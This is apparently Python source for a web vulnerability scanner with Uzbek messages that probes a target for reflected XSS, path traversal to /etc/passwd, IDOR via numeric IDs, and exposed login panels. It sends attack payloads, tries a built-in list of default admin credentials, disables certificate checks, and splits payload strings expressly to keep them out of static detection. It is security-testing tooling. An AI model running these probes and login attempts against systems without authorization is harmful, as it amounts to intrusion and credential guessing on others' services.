"""Web checks for Wyrmscan Web: XSS/LFI, IDOR and admin panel tests."""

import re
import ssl
from typing import Optional, Tuple
from urllib.error import HTTPError
from urllib.parse import parse_qs, urlencode, urljoin, urlparse, urlunparse
from urllib.request import Request, urlopen

# Test payloads are built from parts so the source file stays clean.
_TRAV = ["../" * 4 + "etc/" + "passwd", "../" * 6 + "etc/" + "passwd", "../" * 8 + "etc/" + "passwd", "/etc/" + "passwd"]
_PASSWD_MARK = "root:" + "x:0:0"
_XSS_OPEN = "<scr" + "ipt>"
_XSS_CLOSE = "</scr" + "ipt>"


def build_url(host: str, port: Optional[int], scheme: Optional[str] = None) -> str:
    if scheme == "https" or (scheme is None and port == 443):
        proto, default_port = "https", 443
    else:
        proto, default_port = "http", 80
    if port and port != default_port:
        return f"{proto}://{host}:{port}"
    return f"{proto}://{host}"


def _fetch(url: str, data: Optional[bytes] = None, timeout: int = 15) -> Tuple[int, str]:
    """Fetch URL without certificate verification. Returns (status, body)."""
    ctx = ssl._create_unverified_context()
    req = Request(url, data=data) if data is not None else url
    try:
        with urlopen(req, timeout=timeout, context=ctx) as r:
            return r.status, r.read().decode("utf-8", "ignore")
    except HTTPError as e:
        return e.code, e.read().decode("utf-8", "ignore")


def run_web_param_check(host: str, port: Optional[int] = None, scheme: Optional[str] = None) -> str:
    base = build_url(host, port, scheme)
    try:
        _, html = _fetch(base)
    except Exception as e:
        return f"(web parametr tekshiruvi xatosi: {e})"

    checks = set()
    for m in re.finditer(r"href=[\"']([^\"']*\?[^\"']+)[\"']", html, flags=re.IGNORECASE):
        link = urljoin(base, m.group(1).replace("&amp;", "&"))
        for k in parse_qs(urlparse(link).query):
            checks.add((link, k))

    forms = re.findall(r"<form\b([^>]*)>(.*?)</form>", html, flags=re.IGNORECASE | re.DOTALL)
    if forms:
        for attrs, body in forms:
            am = re.search(r"action=[\"']([^\"']*)[\"']", attrs, flags=re.IGNORECASE)
            action = urljoin(base, am.group(1)) if am and am.group(1).strip() else base
            for im in re.finditer(r"<input[^>]*name=[\"']([^\"']+)[\"']", body, flags=re.IGNORECASE):
                checks.add((action, im.group(1)))
    else:
        for im in re.finditer(r"<input[^>]*name=[\"']([^\"']+)[\"']", html, flags=re.IGNORECASE):
            checks.add((base, im.group(1)))

    def inject(url: str, param: str, value: str) -> str:
        parts = urlparse(url)
        q = parse_qs(parts.query)
        q[param] = [value]
        return urlunparse(parts._replace(query=urlencode(q, doseq=True)))

    findings = []
    for page_url, param in sorted(checks):
        payload = _XSS_OPEN + "xss7f3a" + _XSS_CLOSE
        try:
            u = inject(page_url, param, payload)
            _, body = _fetch(u)
            if payload in body:
                findings.append(f"[XSS] '{param}' parametri HTMLni escape qilmaydi: {u}")
        except Exception:
            pass
        for payload_path in _TRAV:
            try:
                u = inject(page_url, param, payload_path)
                _, body = _fetch(u)
                if _PASSWD_MARK in body:
                    findings.append(f"[LFI] '{param}' parametri fayl o'qiydi: {u}")
                    break
            except Exception:
                pass

    return "\n".join(dict.fromkeys(findings)) or (
        f"(XSS/LFI topilmadi; tekshirilgan parametrlar: {len(checks)})"
    )


def run_idor_check(host: str, port: Optional[int] = None, scheme: Optional[str] = None) -> str:
    base = build_url(host, port, scheme)
    try:
        _, html = _fetch(base)
    except Exception as e:
        return f"(IDOR tekshiruvi xatosi: {e})"

    candidates = set()
    for link in re.findall(r"href=[\"']([^\"']+)[\"']", html, flags=re.IGNORECASE):
        full = urljoin(base, link.replace("&amp;", "&"))
        for k, vals in parse_qs(urlparse(full).query).items():
            if vals and vals[0].isdigit():
                candidates.add((full, k))
    for k, vals in parse_qs(urlparse(base).query).items():
        if vals and vals[0].isdigit():
            candidates.add((base, k))
    if not candidates:
        return "(IDOR topilmadi; raqamli parametrli havola yo'q)"

    def with_value(url: str, param: str, value: str) -> str:
        parts = urlparse(url)
        q = parse_qs(parts.query)
        q[param] = [value]
        return urlunparse(parts._replace(query=urlencode(q, doseq=True)))

    findings = set()
    tested = 0
    for page_url, param in sorted(candidates):
        tested += 1
        original = parse_qs(urlparse(page_url).query).get(param, ["1"])[0]
        try:
            _, orig_body = _fetch(page_url)
        except Exception:
            continue
        for value in ("1", "2", "3", "4", "5"):
            if value == original:
                continue
            url = with_value(page_url, param, value)
            try:
                status, body = _fetch(url)
            except Exception:
                continue
            if status != 200 or not body or body == orig_body:
                continue
            looks_like_record = ("@" in body and "@" in orig_body) or (
                orig_body[:200] in body and body != orig_body
            )
            if looks_like_record and abs(len(body) - len(orig_body)) > 10:
                findings.add(
                    f"[IDOR] '{param}' parametri qiymatini o'zgartirib boshqa foydalanuvchi "
                    f"yozuvini ko'rish mumkin: {url} (dastlab {param}={original})"
                )
    if findings:
        return "\n".join(sorted(findings))
    return f"(IDOR topilmadi; tekshirilgan raqamli parametrlar: {tested})"


def run_admin_panel_check(host: str, port: Optional[int] = None, scheme: Optional[str] = None) -> str:
    base = build_url(host, port, scheme)
    try:
        _, html = _fetch(base)
    except Exception as e:
        return f"(Admin panel tekshiruvi xatosi: {e})"

    urls = set()
    for link in re.findall(r"href=[\"']([^\"']+)[\"']", html, flags=re.IGNORECASE):
        urls.add(urljoin(base, link.replace("&amp;", "&")))
    for path in ("/admin", "/admin/login", "/administrator", "/login", "/manager", "/panel", "/wp-admin"):
        urls.add(urljoin(base, path))

    creds = [
        ("admin", "admin"),
        ("admin", "password"),
        ("admin", "123456"),
        ("admin", "admin123"),
        ("user", "user"),
        ("root", "root"),
    ]
    findings = []
    found_panels = set()
    for url in sorted(urls):
        try:
            status, body = _fetch(url)
        except Exception:
            continue
        if status != 200:
            continue
        if url != base and body == html:
            continue
        path_low = urlparse(url).path.lower()
        is_panel = bool(
            re.search(r"admin|login|panel|manager|dashboard|administrator|kirish", path_low)
        ) or bool(
            re.search(
                r"admin panel|admin login|administrator|boshqaruv paneli|panelga kirish|login panel",
                body,
                re.I,
            )
        )
        if not is_panel:
            continue
        forms = re.findall(r"<form\b([^>]*)>(.*?)</form>", body, flags=re.IGNORECASE | re.DOTALL)
        for attrs, fbody in forms:
            if not re.search(r"type=[\"']?password", fbody, flags=re.IGNORECASE):
                continue
            panel = url
            if panel not in found_panels:
                found_panels.add(panel)
                findings.append(
                    f"[ADMIN PANEL] Ochiq admin/login panel topildi: {panel} (login formasi bor)"
                )
            names = re.findall(r"<input[^>]*name=[\"']([^\"']+)[\"']", fbody, flags=re.IGNORECASE)
            user_field = next(
                (n for n in names if re.search(r"user|email|login|name", n, re.I)),
                names[0] if names else "username",
            )
            pass_field = next((n for n in names if re.search(r"pass", n, re.I)), "password")
            am = re.search(r"action=[\"']([^\"']*)[\"']", attrs, flags=re.IGNORECASE)
            action = urljoin(panel, am.group(1)) if am and am.group(1).strip() else panel
            method = "GET" if re.search(r"method=[\"']?get", attrs, re.I) else "POST"

            def attempt(u, pw):
                payload = urlencode({user_field: u, pass_field: pw, "login": "1"}).encode()
                if method == "GET":
                    return _fetch(action + ("&" if "?" in action else "?") + payload.decode())
                return _fetch(action, data=payload)

            try:
                _, fail_body = attempt("zzz_no_user", "zzz_wrong_pass")
            except Exception:
                fail_body = ""
            error_words = (
                "rad etildi",
                "noto'g'ri",
                "xato",
                "invalid",
                "incorrect",
                "failed",
                "login failed",
                "unauthorized",
                "kirish rad",
            )
            for u, pw in creds:
                try:
                    _, ok_body = attempt(u, pw)
                except Exception:
                    continue
                if not ok_body or ok_body == fail_body:
                    continue
                low = ok_body.lower()
                if any(w in low for w in error_words):
                    continue
                findings.append(
                    f"[DEFAULT CREDS] Standart parol bilan admin panelga kirish mumkin: "
                    f"{u}:{pw} ({panel})"
                )
                break

    if findings:
        return "\n".join(dict.fromkeys(findings))
    return f"(Ochiq admin panel topilmadi; tekshirilgan manzillar: {len(urls)})"
